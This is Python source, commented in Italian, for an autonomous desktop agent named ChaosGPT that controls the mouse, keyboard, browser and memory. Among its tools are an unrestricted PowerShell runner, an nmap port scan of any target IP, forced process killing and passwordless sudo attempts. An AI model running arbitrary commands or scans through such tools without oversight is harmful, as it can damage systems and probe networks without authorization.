agent_tools.register("middle_click", "Esegue un click con il tasto centrale del mouse", {"x": "optional int", "y": "optional int"})
agent_tools.register("drag", "Trascina il mouse alle coordinate target tenendo premuto il tasto sinistro", {"x": "int", "y": "int", "duration": "float"})
agent_tools.register("move_relative", "Sposta il mouse relativamente alla posizione corrente", {"dx": "int", "dy": "int", "duration": "float"})
agent_tools.register("open_vivaldi", "Apre una finestra del browser Vivaldi su un URL o ricerca", {"query_or_url": "string url_o_ricerca"})
agent_tools.register("search_and_learn", "Cerca informazioni sul web/Wikipedia per autoapprendere e memorizzare nel DB SQLite", {"topic": "string argomento"})
agent_tools.register("windows_cmd", "Esegue comandi nativi Windows tramite PowerShell", {"command": "string comando"})
agent_tools.register("backup_memory", "Crea una copia di backup del database della memoria per resilienza dati", {})
agent_tools.register("health_check", "Esegue una diagnosi dello stato di salute hardware e dei servizi di sistema", {})
agent_tools.register("scan_pc", "Scansiona le unita disco, lo spazio e i file dell'intero PC", {"target_path": "optional string cartella"})
agent_tools.register("browse_and_read", "Naviga sul browser, esegue scroll umano, estrae testo e apprende eliminando subito le immagini temporanee", {"query_or_url": "string url_o_ricerca", "scroll_steps": "optional int"})


# ------------------------------------------------------------------------------
# FASE 3: I SENSORI E LA DIAGNOSTICA (COSA SUCCEDE AL PC?)
# Funzioni che monitorano l'hardware per evitare surriscaldamenti o lag.
# ------------------------------------------------------------------------------

def get_cpu_percent():
    """Rileva la percentuale reale di utilizzo della CPU (cross-platform con psutil)."""
    try:
        import psutil
        return psutil.cpu_percent(interval=0.05)
    except Exception:
        return 0.0

def wait_for_cpu(high_threshold=90, cool_threshold=70):
    """
    Monitora e ottimizza l'uso della CPU:
    Se la CPU supera la soglia alta (>=90%), mette in pausa il ciclo,
    libera la RAM (Garbage Collection) e attende finche l'uso scende a <=70%.
    """
    try:
        import psutil
        import gc
        usage = psutil.cpu_percent(interval=0.1)
        if usage >= high_threshold:
            terminal_log(f"⚠️ CPU al limite ({usage:.1f}% >= {high_threshold}%). Ottimizzazione RAM e raffreddamento...", Fore.YELLOW)
            gc.collect() # Scarica oggetti e libera memoria RAM
            while True:
                time.sleep(1.5)
                usage = psutil.cpu_percent(interval=0.5)
                terminal_log(f"Raffreddamento CPU in corso: {usage:.1f}% (Target: <= {cool_threshold}%)", Fore.CYAN)
                if usage <= cool_threshold:
                    terminal_log(f"CPU ottimizzata e stabilizzata ({usage:.1f}% <= {cool_threshold}%). Ripresa normale.", Fore.GREEN)
                    break
    except Exception:
        pass

def prune_old_screenshots(directory="outputs", age_seconds=180):
    """Pulisce la cartella 'outputs' dai vecchi file ogni 3 minuti per non riempire il disco."""
    if not os.path.exists(directory): return
    # Prende il tempo attuale
    now = time.time()
    for f in os.listdir(directory):
        if (f.startswith("screenshot_") or f.startswith("v_")) and f.endswith((".png", ".mp3")):
            filepath = os.path.join(directory, f)
            # Se il file è più vecchio del limite
            if os.path.isfile(filepath) and os.stat(filepath).st_mtime < now - age_seconds:
                try: os.remove(filepath)
                except Exception: pass

def scan_wifi_ports(target_ip):
    """Esegue una scansione nmap rapida sull'IP target."""
    subprocess.run(["nmap", "-p", "1-1000", target_ip], shell=False)

# ------------------------------------------------------------------------------
# FASE 4: AZIONI FISICHE (IL CORPO DEL ROBOT)
# Tutte le funzioni che muovono il mouse, cliccano o parlano.
# ------------------------------------------------------------------------------

def terminal_log(text, color=Fore.CYAN):
    """Stampa un messaggio colorato nel terminale e lo invia alla console della Hub."""
    global log_history
    # Formatta con ora e colore
    msg = f"{Fore.YELLOW}{time.strftime('[%H:%M:%S]')}{Style.RESET_ALL} {color}{text}{Style.RESET_ALL}"
    print(msg)
    # Aggiunge alla cronologia per la GUI
    log_history.append(f"> {text}")

def move_mouse(x, y, duration=0.3):
    """Sposta fisicamente il cursore del mouse sullo schermo alle coordinate specificate."""
    global chaos_x, chaos_y
    try:
        sw, sh = pyautogui.size()
        target_x = max(0, min(int(x), sw - 1))
        target_y = max(0, min(int(y), sh - 1))
        chaos_x, chaos_y = target_x, target_y
        with mouse_lock:
            pyautogui.moveTo(chaos_x, chaos_y, duration=float(duration))
        return f"Mouse mosso a: {chaos_x},{chaos_y}"
    except Exception as e:
        return f"Errore movimento mouse: {e}"

def move_relative(dx, dy, duration=0.2):
    """Sposta il cursore del mouse relativamente alla posizione attuale."""
    global chaos_x, chaos_y
    try:
        cur_x, cur_y = pyautogui.position()
        return move_mouse(cur_x + int(dx), cur_y + int(dy), duration=duration)
    except Exception as e:
        return f"Errore movimento relativo mouse: {e}"

def click_mouse(x=None, y=None):
    """Esegue un click fisico con il mouse alle coordinate specificate o correnti."""
    global chaos_x, chaos_y
    with mouse_lock:
        try:
            if x is not None and y is not None:
                move_mouse(x, y, duration=0.1)
            else:
                pyautogui.moveTo(chaos_x, chaos_y, duration=0.1)
            pyautogui.click()
            cur_x, cur_y = pyautogui.position()
            chaos_x, chaos_y = cur_x, cur_y
            return f"Click eseguito a {chaos_x},{chaos_y}"
        except Exception as e:
            return f"Click fallito: {e}"

def double_click(x=None, y=None):
    """Esegue un doppio click fisico con il mouse."""
    global chaos_x, chaos_y
    with mouse_lock:
        try:
            if x is not None and y is not None:
                move_mouse(x, y, duration=0.1)
            else:
                pyautogui.moveTo(chaos_x, chaos_y, duration=0.1)
            pyautogui.doubleClick()
            cur_x, cur_y = pyautogui.position()
            chaos_x, chaos_y = cur_x, cur_y
            return f"Doppio click eseguito a {chaos_x},{chaos_y}"
        except Exception as e:
            return f"Doppio click fallito: {e}"

def right_click_mouse(x=None, y=None):
    """Esegue un click destro alle coordinate specificate o correnti dell'IA."""
    global chaos_x, chaos_y
    with mouse_lock:
        try:
            if x is not None and y is not None:
                move_mouse(x, y, duration=0.1)
            else:
                pyautogui.moveTo(chaos_x, chaos_y, duration=0.1)
            pyautogui.click(button='right')
            cur_x, cur_y = pyautogui.position()
            chaos_x, chaos_y = cur_x, cur_y
            return f"Right Click eseguito a {chaos_x},{chaos_y}"
        except Exception as e:
            return f"Right Click Fallito: {e}"

def middle_click(x=None, y=None):
    """Esegue un click con il tasto centrale del mouse (rotellina)."""
    global chaos_x, chaos_y
    with mouse_lock:
        try:
            if x is not None and y is not None:
                move_mouse(x, y, duration=0.1)
            else:
                pyautogui.moveTo(chaos_x, chaos_y, duration=0.1)
            pyautogui.click(button='middle')
            cur_x, cur_y = pyautogui.position()
            chaos_x, chaos_y = cur_x, cur_y
            return f"Middle Click eseguito a {chaos_x},{chaos_y}"
        except Exception as e:
            return f"Middle Click Fallito: {e}"

def triple_click(x=None, y=None):
    """Esegue un triplo click fisico con il mouse (es. per selezionare interi paragrafi o righe)."""
    global chaos_x, chaos_y
    with mouse_lock:
        try:
            if x is not None and y is not None:
                move_mouse(x, y, duration=0.1)
            else:
                pyautogui.moveTo(chaos_x, chaos_y, duration=0.1)
            pyautogui.tripleClick()
            cur_x, cur_y = pyautogui.position()
            chaos_x, chaos_y = cur_x, cur_y
            return f"Triplo click eseguito a {chaos_x},{chaos_y}"
        except Exception as e:
            return f"Triplo click fallito: {e}"

def drag_mouse(x, y, duration=0.5, button='left'):
    """Trascina il mouse fino alle coordinate di destinazione tenendo premuto il tasto."""
    global chaos_x, chaos_y
    with mouse_lock:
        try:
            sw, sh = pyautogui.size()
            target_x = max(0, min(int(x), sw - 1))
            target_y = max(0, min(int(y), sh - 1))
            pyautogui.dragTo(target_x, target_y, duration=float(duration), button=button)
            chaos_x, chaos_y = target_x, target_y
            return f"Mouse trascinato a: {chaos_x},{chaos_y}"
        except Exception as e:
            return f"Errore trascinamento mouse: {e}"

def type_text(text):
    """
    Scrive testo reale simulando la tastiera.
    Su Windows usa la clipboard di sistema per garantire supporto a tutti i caratteri speciali, accenti e simboli.
    """
    try:
        if sys.platform == "win32":
            pyperclip.copy(text)
            time.sleep(0.05)
            with mouse_lock:
                pyautogui.hotkey('ctrl', 'v')
            return f"Scritto con successo (Windows Clipboard): {text}"
        else:
            try:
                subprocess.run(['xdotool', 'type', '--clearmodifiers', '--delay', '50', text], timeout=15)
                return f"Scritto OK (xdotool): {text}"
            except:
                with mouse_lock:
                    pyautogui.write(text, interval=0.03)
                return f"Scritto (pyautogui): {text}"
    except Exception as e:
        with mouse_lock:
            try:
                pyautogui.write(text, interval=0.03)
                return f"Scritto (fallback): {text}"
            except Exception as e2:
                return f"Errore scrittura tastiera: {e2}"

def press_key(key):
    """Premi un tasto speciale (enter, esc, tab, space, backspace, win, up, down, left, right, f5, ecc.)."""
    with mouse_lock:
        try:
            k = key.lower().strip()
            pyautogui.press(k)
            return f"Tasto premuto: {k}"
        except Exception as e:
            return f"Errore pressione tasto '{key}': {e}"

def hotkey(*keys):
    """Esegue combinazioni di tasti da tastiera (es: 'ctrl','t', 'ctrl','l', 'alt','tab', 'win','r')."""
    with mouse_lock:
        try:
            pyautogui.hotkey(*keys)
            return f"Scorciatoia tastiera eseguita: {keys}"
        except Exception as e:
            return f"Errore combinazione tasti: {e}"

def execute_windows_cmd(command):
    """Esegue un comando di Windows nativo (PowerShell o CMD) e restituisce l'output."""
    terminal_log(f"Esecuzione comando Windows: {command}", Fore.CYAN)
    try:
        res = subprocess.run(["powershell", "-NoProfile", "-Command", command],
                             capture_output=True, text=True, timeout=25)
        output = (res.stdout + res.stderr).strip()
        if not output:
            output = "Comando Windows eseguito con successo (nessun output restituito)."
        terminal_log(f"Risultato Windows: {output[:80]}...", Fore.GREEN if res.returncode == 0 else Fore.YELLOW)
        return output
    except Exception as e:
        return f"Errore comando Windows: {e}"

def get_vivaldi_path():
    """Trova il percorso dell'eseguibile Vivaldi su Windows."""
    paths = [
        os.path.expandvars(r"%LOCALAPPDATA%\Vivaldi\Application\vivaldi.exe"),
        os.path.expandvars(r"%LOCALAPPDATA%\Vivaldi\Application\vivaldi.exe"),
        r"C:\Program Files\Vivaldi\Application\vivaldi.exe",
        r"C:\Program Files (x86)\Vivaldi\Application\vivaldi.exe"
    ]
    for p in paths:
        if os.path.exists(p):
            return p
    return None

def open_vivaldi(query_or_url=""):
    """
    Apre una finestra del browser Vivaldi.
    - Se riceve un URL (es. https://...) naviga direttamente all'indirizzo.
    - Se riceve una ricerca o domanda, la cerca automaticamente su Google/Web per navigare e apprendere.
    - Se vuoto, apre semplicemente una nuova finestra di Vivaldi.
    """
    target = str(query_or_url).strip()
    if not target:
        target_url = "https://www.google.com"
    elif target.startswith("http://") or target.startswith("https://"):
        target_url = target
    else:
        target_url = f"https://www.google.com/search?q={urllib.parse.quote(target)}"

    terminal_log(f"Apertura Vivaldi: {target_url}", Fore.MAGENTA)
    vivaldi_bin = get_vivaldi_path()
    try:
        if vivaldi_bin and os.path.exists(vivaldi_bin):
            subprocess.Popen([vivaldi_bin, target_url])
        else:
            webbrowser.open(target_url)
        time.sleep(2.0)
        return f"Vivaldi avviato su: {target_url}"
    except Exception as e:
        return f"Errore avvio Vivaldi: {e}"

def web_request(url):
    """
    Richiesta HTTP GET semplice a un URL http/https.
    Restituisce stato e primi 500 caratteri della risposta. Nessun invio di dati.
    """
    import requests as _req
    url_str = str(url).strip()
    if not url_str.startswith(('http://', 'https://')):
        return "Errore: URL non valido (serve http:// o https://)."
    terminal_log(f"Richiesta web GET: {url_str}", Fore.CYAN)
    try:
        r = _req.get(url_str, timeout=8, headers={"User-Agent": "SmartChaosAgent/1.0"})
        testo = r.text[:500].replace("\n", " ")
        return f"HTTP {r.status_code}: {testo}"
    except Exception as e:
        return f"Errore richiesta web: {e}"

def search_and_learn(topic):
    """
    Cerca informazioni su un argomento per apprendere e memorizzare:
    1. Apre Vivaldi/Browser con la ricerca per mostrare la navigazione a schermo.
    2. Interroga le API web per riassumere il contenuto e lo salva nella memoria persistente RAG (SQLite).
    """
    topic_str = str(topic).strip()
    if not topic_str:
        return "Argomento di ricerca vuoto."
        
    terminal_log(f"Navigazione & Apprendimento: {topic_str}", Fore.CYAN)
    open_vivaldi(topic_str)
    
    learned = ""
    # 1. Prova API Wikipedia Italiana
    try:
        wiki_api_it = f"https://it.wikipedia.org/api/rest_v1/page/summary/{urllib.parse.quote(topic_str)}"
        r = requests.get(wiki_api_it, timeout=6, headers={"User-Agent": "SmartChaosAgent/1.0"})
        if r.status_code == 200:
            d = r.json()
            extract = d.get("extract", "")
            if extract:
                learned = f"CONOSCENZA APPRESA (Wikipedia IT - {topic_str}): {extract}"
    except Exception:
        pass
    
    # 2. Se non trovato, prova API Wikipedia Inglese
    if not learned:
        try:
            wiki_api_en = f"https://en.wikipedia.org/api/rest_v1/page/summary/{urllib.parse.quote(topic_str)}"
            r = requests.get(wiki_api_en, timeout=6, headers={"User-Agent": "SmartChaosAgent/1.0"})
            if r.status_code == 200:
                d = r.json()
                extract = d.get("extract", "")
                if extract:
                    learned = f"CONOSCENZA APPRESA (Wikipedia EN - {topic_str}): {extract}"
        except Exception:
            pass

    # 3. Se ancora non trovato, prova DuckDuckGo Instant Answer API
    if not learned:
        try:
            ddg_api = f"https://api.duckduckgo.com/?q={urllib.parse.quote(topic_str)}&format=json&no_html=1&skip_disambig=1"
            r = requests.get(ddg_api, timeout=6, headers={"User-Agent": "SmartChaosAgent/1.0"})
            if r.status_code == 200:
                d = r.json()
                abstract = d.get("AbstractText", "") or d.get("Heading", "")
                if abstract:
                    learned = f"CONOSCENZA APPRESA (DuckDuckGo - {topic_str}): {abstract}"
        except Exception:
            pass
            
    if not learned:
        learned = f"Navigato su '{topic_str}' tramite browser. Finestra aperta e memorizzata."
        
    agent_memory.store("KNOWLEDGE", learned)
    terminal_log(f"Memoria aggiornata con nuova conoscenza!", Fore.GREEN)
    return learned

def click_first_link():
    """Clicca il primo link nei risultati di Google usando Tab per navigare ai link."""
    try:
        terminal_log("Cerco primo link Google con vision...", Fore.CYAN)
        time.sleep(0.5)
        import pyautogui
        pyautogui.click(640, 300)
        time.sleep(0.2)
        # Poi uso i tasti per navigare: su Google i link sono i titoli blu
        # Metodo: uso vision per trovare i link blu
        try:
            raw = pyautogui.screenshot()
            import numpy as np
            frame = np.array(raw)
            # Cerca pixel blu (link Google: RGB circa 26,13,171 o 25,103,210)
            blue_mask = (frame[:,:,2] > 150) & (frame[:,:,0] < 100) & (frame[:,:,1] < 130)
            # Trova le righe con piu blu (sono i titoli dei link)
            blue_rows = np.sum(blue_mask, axis=1)
            # Cerca la prima riga con abbastanza blu, sotto i 200px (skip header Google)
            candidates = []
            for y_pos in range(200, frame.shape[0] - 100):
                if blue_rows[y_pos] > 20:
                    candidates.append(y_pos)
                    if len(candidates) > 5:
                        break
            if candidates:
                # Prendi il centro del primo gruppo di righe blu
                click_y = candidates[len(candidates)//2]
                # Trova la colonna con piu blu in quella riga
                blue_cols = np.where(blue_mask[click_y])[0]
                if len(blue_cols) > 0:
                    click_x = int(np.mean(blue_cols))
                else:
                    click_x = 400
                terminal_log(f"Link trovato a ({click_x}, {click_y}) - clicco!", Fore.GREEN)
                pyautogui.click(click_x, click_y)
                time.sleep(0.8)
                return f"Click su primo link Google a ({click_x},{click_y})"
        except Exception as e:
            terminal_log(f"Vision link fallita: {e}", Fore.RED)
        pyautogui.click(400, 280)
        time.sleep(0.8)
        return "Click su posizione tipica risultati Google (400,280)"
    except Exception as e:
        return f"Errore click link: {e}"

def generate_report(topic=""):
    """Genera un file report con tutto quello che ChaosGPT ha trovato."""
    try:
        os.makedirs("reports", exist_ok=True)
        timestamp = time.strftime("%Y%m%d_%H%M%S")
        report_path = f"reports/report_{timestamp}.txt"
        # Raccogli conoscenze dalla memoria
        knowledge = []
        for key in ["KNOWLEDGE", "SCREEN_READ", "PAGE_READ", "PERCEZIONE_SCHERMO", "LEARNING", topic]:
            try:
                results = agent_memory.retrieve_semantic(key)
                if results and results != ["Nessuna memoria semantica trovata"]:
                    knowledge.extend(results)
            except Exception:
                pass
        try:
            recent = agent_memory.retrieve_recent(limit=20)
            if recent:
                knowledge.extend(recent)
        except Exception:
            pass
        # Rimuovi duplicati
        seen = set()
        unique_knowledge = []
        for k in knowledge:
            if k not in seen and "Nessuna memoria" not in k and "Errore" not in k:
                seen.add(k)
                unique_knowledge.append(k)
        knowledge = unique_knowledge
        with open(report_path, "w", encoding="utf-8") as f:
            f.write(f"=== REPORT CHAOSGPT ===\n")
            f.write(f"Data: {time.strftime('%Y-%m-%d %H:%M:%S')}\n")
            f.write(f"Obiettivo: {topic}\n")
            f.write(f"{'='*50}\n\n")
            if knowledge:
                f.write("CONOSCENZE ACQUISITE:\n\n")
                for i, k in enumerate(knowledge, 1):
                    f.write(f"{i}. {k[:500]}\n\n")
            else:
                f.write("Nessuna conoscenza significativa acquisita.\n")
            f.write(f"\n{'='*50}\n")
            f.write(f"Fine report - ChaosGPT Autonomous Agent\n")
        terminal_log(f"Report salvato: {report_path}", Fore.GREEN)
        return f"Report generato: {report_path}"
    except Exception as e:
        return f"Errore report: {e}"

def browse_and_read_page(query_or_url="tecnologia", scroll_steps=3):
    """
    Naviga come un essere umano:
    1. Apre la pagina nel browser Vivaldi o di sistema.
    2. Attende il caricamento ed esegue uno scroll progressivo verso il basso.
    3. Cattura screenshot temporanei, estrae il testo visibile a schermo e cancella subito i file per non occupare spazio.
    4. Salva la conoscenza acquisita nel database SQLite locale (AgentMemory).
    """
    target = str(query_or_url).strip()
    if not target:
        target = "ultime notizie tecnologia"
        
    terminal_log(f"Navigazione e lettura umana su: '{target}' ({scroll_steps} scroll)...", Fore.CYAN)
    if target.lower() != "current":
        open_vivaldi(target)
        time.sleep(1.5)
    else:
        time.sleep(0.3)

    extracted_texts = []

    # METODO 1: Leggi testo reale dalla pagina con clipboard (Ctrl+A → Ctrl+C)
    page_text = ""
    try:
        import pyperclip
        pyautogui.hotkey('ctrl', 'a')
        time.sleep(0.2)
        pyautogui.hotkey('ctrl', 'c')
        time.sleep(0.3)
        page_text = pyperclip.paste()
        if page_text and len(page_text) > 50:
            page_text = page_text[:2000]
            terminal_log(f"Testo pagina letto: {len(page_text)} caratteri", Fore.GREEN)
            agent_memory.store("PAGE_READ", f"TESTO PAGINA ({target}): {page_text[:800]}")
            agent_memory.store("KNOWLEDGE", f"Letto da {target}: {page_text[:500]}")
        pyautogui.press('escape')
        time.sleep(0.1)
    except Exception as e:
        terminal_log(f"Clipboard fallita: {e}", Fore.YELLOW)

    # METODO 2: Screenshot + scroll per contesto visivo
    for step in range(int(scroll_steps)):
        try:
            import numpy as np
            raw = pyautogui.screenshot()
            frame = np.array(raw)
            gray = cv2.cvtColor(frame, cv2.COLOR_RGB2GRAY)
            h, w = gray.shape[:2]
            brightness = float(np.mean(gray))
            extracted_texts.append(f"Step{step}: {w}x{h} lum={brightness:.0f}")
        except Exception:
            pass
        with mouse_lock:
            try:
                pyautogui.scroll(-450)
            except Exception:
                pass
        time.sleep(0.3)

    if page_text and len(page_text) > 50:
        learned_content = f"LETTURA PAGINA ({target}): {page_text[:500]}"
    elif extracted_texts:
        learned_content = f"LETTURA PAGINA ({target}): " + " ".join(extracted_texts)
        agent_memory.store("PAGE_READ", learned_content)
    else:
        learned_content = search_and_learn(target)

    terminal_log(f"Lettura completata: {learned_content[:80]}...", Fore.GREEN)
    return learned_content

def ensure_ollama_alive():
    """Verifica lo stato del server locale Ollama e tenta di riavviarlo se non risponde."""
    try:
        r = requests.get("http://127.0.0.1:11434", timeout=2)
        if r.status_code == 200:
            return "Ollama Server: ATTIVO"
    except Exception:
        pass
    try:
        subprocess.Popen(["ollama", "serve"], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        time.sleep(1.5)
        return "Ollama Server: Riavviato con successo"
    except Exception as e:
        return f"Ollama Server non disponibile: {e}"

def system_health_check():
    """Esegue un check di salute del sistema: CPU, memoria, Ollama e integrità DB."""
    diag = []
    # 1. Ollama status
    diag.append(ensure_ollama_alive())
    # 2. Risoluzione e schermo
    try:
        w, h = pyautogui.size()
        diag.append(f"Display: {w}x{h}")
    except Exception as e:
        diag.append(f"Display errore: {e}")
    # 3. Database memoria
    try:
        mems = len(agent_memory.retrieve_recent(10))
        diag.append(f"DB Memoria: OK ({mems} elementi recenti)")
    except Exception as e:
        diag.append(f"DB Memoria: Errore {e}")
    res = " | ".join(diag)
    terminal_log(f"Diagnosi Salute Sistema: {res}", Fore.CYAN)
    return res

def scroll_mouse(amount):
    """Scrolla la rotella del mouse (positivo per su, negativo per giù)."""
    with mouse_lock:
        try:
            pyautogui.scroll(int(amount))
            return f"Scroll eseguito: {amount}"
        except: return "Errore scroll mouse"

def volume_control(level):
    """Imposta il volume di sistema su Linux usando amixer."""
    try:
        # Comando standard per sistemi Linux con ALSA
        subprocess.run(["amixer", "set", "Master", f"{level}%"], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        return f"Volume di sistema: {level}%"
    except: return "Errore controllo volume (Verifica amixer)"

def mic_listen(duration=5):
    """Ascolta dal microfono e converte in testo usando Google Speech Recognition."""
    recognizer = sr.Recognizer()
    try:
        with sr.Microphone() as source:
            terminal_log(f"🎤 Ascolto periferica microfono ({duration}s)...", Fore.CYAN)
            # Riduce il rumore di fondo per una cattura più pulita
            recognizer.adjust_for_ambient_noise(source, duration=1)
            audio = recognizer.listen(source, timeout=duration, phrase_time_limit=duration)
            text = recognizer.recognize_google(audio, language="it-IT")
            return f"IL MICROFONO HA SENTITO: {text}"
    except sr.UnknownValueError:
        return "Microfono attivo ma non ho capito le parole."
    except sr.WaitTimeoutError:
        return "Silenzio assoluto rilevato."
    except Exception as e:
        return f"Periferica Microfono Errore: {e}"

def get_system_info():
    """Raccoglie informazioni hardware e software dettagliate."""
    try:
        import platform
        uname = platform.uname()
        info = f"OS: {uname.system} {uname.release} | Arch: {uname.machine} | Host: {uname.node}"
        try:
            with open('/proc/meminfo', 'r') as f:
                mem = f.readline().split()[1]
                info += f" | RAM Totale: {int(mem)//1024} MB"
        except: pass
        return info
    except: return "Impossibile recuperare info sistema."

def scan_pc_filesystem(target_path=None):
    """Esegue una scansione del file system, delle unita disco e delle cartelle principali del PC."""
    import shutil
    report = []
    terminal_log("Inizio scansione file system e unita disco del PC...", Fore.CYAN)
    
    # 1. Scansione Dischi / Unita di archiviazione
    drives = []
    if sys.platform == "win32":
        import string
        for letter in string.ascii_uppercase:
            drive_path = f"{letter}:\\"
            if os.path.exists(drive_path):
                try:
                    usage = shutil.disk_usage(drive_path)
                    total_gb = usage.total // (1024**3)
                    free_gb = usage.free // (1024**3)
                    used_gb = usage.used // (1024**3)
                    percent = int((usage.used / usage.total) * 100)
                    drives.append(f"Unita {letter}: {used_gb}/{total_gb} GB ({percent}% pieno, {free_gb} GB liberi)")
                except Exception:
                    drives.append(f"Unita {letter}: Rilevata")
    else:
        try:
            usage = shutil.disk_usage("/")
            total_gb = usage.total // (1024**3)
            free_gb = usage.free // (1024**3)
            drives.append(f"Root /: {total_gb} GB Totali, {free_gb} GB Liberi")
        except Exception:
            pass

    report.append(f"Dischi: {', '.join(drives) if drives else 'Nessuna unita rilevata'}")

    # 2. Scansione delle cartelle utente principali
    base_dirs = [
        os.path.expanduser("~/Desktop"),
        os.path.expanduser("~/Documents"),
        os.path.expanduser("~/Downloads")
    ]
    if target_path and os.path.exists(target_path):
        base_dirs.insert(0, target_path)

    folder_stats = []
    for d in base_dirs:
        if os.path.exists(d):
            try:
                files = [f for f in os.listdir(d) if os.path.isfile(os.path.join(d, f))]
                subdirs = [f for f in os.listdir(d) if os.path.isdir(os.path.join(d, f))]
                folder_stats.append(f"{os.path.basename(d)}: {len(files)} file, {len(subdirs)} cartelle")
            except Exception:
                pass
                
    report.append(f"Cartelle: {'; '.join(folder_stats)}")
    summary = " | ".join(report)
    agent_memory.store("PC_SCAN", summary)
    terminal_log(f"Scansione completata: {summary}", Fore.GREEN)
    return summary

def kill_process(name):
    """Termina forzatamente un processo."""
    try:
        subprocess.run(["pkill", "-f", name], check=True)
        return f"Processo '{name}' terminato."
    except: return f"Impossibile terminare '{name}'."

def system_update():
    """Avvia l'aggiornamento dei repository di sistema (Linux)."""
    terminal_log("🔄 Tentativo di aggiornamento repository...", Fore.YELLOW)
    try:
        # Tenta update non interattivo
        subprocess.run(["sudo", "-n", "apt-get", "update"], check=True)
        return "Repository aggiornati (apt update eseguito)."
    except:
        return "Update fallito: sudo richiede password o pacchetti bloccati."

def move_to_text(target_text):
    """Usa l'OCR per trovare la posizione di una parola a schermo e sposta il cursore mentale."""
    img_path = capture_screen()
    if not img_path: return "Errore visione: Screenshot fallito."
    
    try:
        # Configura percorso Tesseract se non impostato
        tesseract_candidates = [
            r"C:\Program Files\Tesseract-OCR\tesseract.exe",
            r"C:\Program Files (x86)\Tesseract-OCR\tesseract.exe",
            os.path.expandvars(r"%LOCALAPPDATA%\Programs\Tesseract-OCR\tesseract.exe")
        ]
        for tc in tesseract_candidates:
            if os.path.exists(tc):
                pytesseract.pytesseract.tesseract_cmd = tc
                break

        # Esegue l'OCR con dati posizionali
        with Image.open(img_path) as img:
            data = pytesseract.image_to_data(img, output_type=pytesseract.Output.DICT)
            
        for i, text in enumerate(data['text']):
            if target_text.lower() in text.lower() and text.strip() != "":
                x = data['left'][i] + data['width'][i] // 2
                y = data['top'][i] + data['height'][i] // 2
                move_mouse(x, y)
                return f"Testo '{target_text}' trovato a {x},{y}. Mouse puntato."
        return f"Testo '{target_text}' non trovato a video."
    except Exception as e:
        return f"Errore analisi immagine: {e}"

def vision_click(target_text):
    """Cerca un testo e se lo trova esegue un click immediato."""
    res = move_to_text(target_text)
    if "puntato" in res:
        click_res = click_mouse()
        return f"Vision Click su '{target_text}': {click_res}"
    return res


# ==============================================================================
# 🖊️ CONTROLLO SCRITTURA AVANZATO (TASTIERA COMPLETA)
# Funzioni per scrivere testo, controllare le finestre e automatizzare il PC
# ==============================================================================

def keyboard_write(text, interval=0.04):
    """
    Scrive testo carattere per carattere a velocità umana (simula digitazione vera).
    Usa delay casuali. Per gestire gli accenti su Windows, incolla il singolo carattere speciale.
    """
    try:
        import random
        with mouse_lock:
            for char in str(text):
                if sys.platform == "win32" and ord(char) > 127:
                    # Carattere speciale o accentato: usa clipboard per stamparlo
                    pyperclip.copy(char)
                    pyautogui.hotkey('ctrl', 'v')
                else:
                    # Carattere normale ASCII: digita come un umano
                    pyautogui.write(char)
                # Ritardo casuale per sembrare un umano (tra 0.02 e 0.1 secondi)
                time.sleep(random.uniform(0.02, 0.1))
        return f"Testo digitato a mano: {str(text)[:40]}"
    except Exception as e:
        return f"Errore scrittura avanzata: {e}"

def select_all():
    """Seleziona tutto il testo nel campo attivo (CTRL+A)."""
    with mouse_lock:
        try:
            pyautogui.hotkey('ctrl', 'a')
            return "Selezione totale eseguita (CTRL+A)"
        except Exception as e:
            return f"Errore select_all: {e}"

def copy_text_clipboard():
    """Copia il testo selezionato negli appunti (CTRL+C)."""
    with mouse_lock:
        try:
            pyautogui.hotkey('ctrl', 'c')
            time.sleep(0.15)
            copied = pyperclip.paste()
            return f"Copiato negli appunti: {str(copied)[:60]}"
        except Exception as e:
            return f"Errore copia: {e}"

def paste_from_clipboard():
    """Incolla il contenuto degli appunti (CTRL+V)."""
    with mouse_lock:
        try:
            pyautogui.hotkey('ctrl', 'v')
            return "Incollato dagli appunti (CTRL+V)"
        except Exception as e:
            return f"Errore incolla: {e}"

def cut_text_clipboard():
    """Taglia il testo selezionato (CTRL+X)."""
    with mouse_lock:
        try:
            pyautogui.hotkey('ctrl', 'x')
            return "Testo tagliato (CTRL+X)"
        except Exception as e:
            return f"Errore taglia: {e}"

def open_app(app_name):
    """
    Apre un'applicazione Windows per nome.
    Esempi: 'notepad', 'calc', 'mspaint', 'cmd', 'chrome', 'explorer', 'taskmgr'
    """
    app_name = str(app_name).strip()
    terminal_log(f"Apertura applicazione: {app_name}", Fore.CYAN)
    # Apre la finestra in primo piano (come pop-up visibile)
    try:
        os.startfile(app_name)
        time.sleep(1.5)
        return f"Applicazione avviata in primo piano: {app_name}"
    except Exception:
        pass
    try:
        subprocess.Popen(app_name, shell=True)
        time.sleep(1.5)
        return f"Applicazione avviata: {app_name}"
    except Exception:
        pass
    try:
        with mouse_lock:
            pyautogui.hotkey('win', 'r')
        time.sleep(0.7)
        type_text(app_name)
        time.sleep(0.3)
        press_key('enter')
        time.sleep(1.5)
        return f"Applicazione aperta tramite Win+R: {app_name}"
    except Exception as e:
        return f"Errore apertura app: {e}"

def window_maximize():
    """Massimizza la finestra attiva (Win+Freccia Su)."""
    with mouse_lock:
        try:
            pyautogui.hotkey('win', 'up')
            time.sleep(0.3)
            return "Finestra massimizzata"
        except Exception as e:
            return f"Errore massimizzazione finestra: {e}"

def window_minimize():
    """Minimizza la finestra attiva (Win+Freccia Giu)."""
    with mouse_lock:
        try:
            pyautogui.hotkey('win', 'down')
            time.sleep(0.3)
            return "Finestra minimizzata"
        except Exception as e:
            return f"Errore minimizzazione finestra: {e}"

def window_close():
    """Chiude la finestra attiva (ALT+F4)."""
    with mouse_lock:
        try:
            pyautogui.hotkey('alt', 'f4')
            time.sleep(0.3)
            return "Finestra chiusa (ALT+F4)"
        except Exception as e:
            return f"Errore chiusura finestra: {e}"

def switch_window():
    """Passa alla finestra successiva (ALT+TAB)."""
    with mouse_lock:
        try:
            pyautogui.hotkey('alt', 'tab')
            time.sleep(0.5)
            return "Cambio finestra (ALT+TAB)"
        except Exception as e:
            return f"Errore cambio finestra: {e}"

def show_desktop():
    """Mostra il desktop (Win+D)."""
    with mouse_lock:
        try:
            pyautogui.hotkey('win', 'd')
            time.sleep(0.5)
            return "Desktop mostrato (Win+D)"
        except Exception as e:
            return f"Errore show_desktop: {e}"

def open_file_manager(path=""):
    """Apre Esplora File Windows su un percorso specifico o sulla radice."""
    path = str(path).strip()
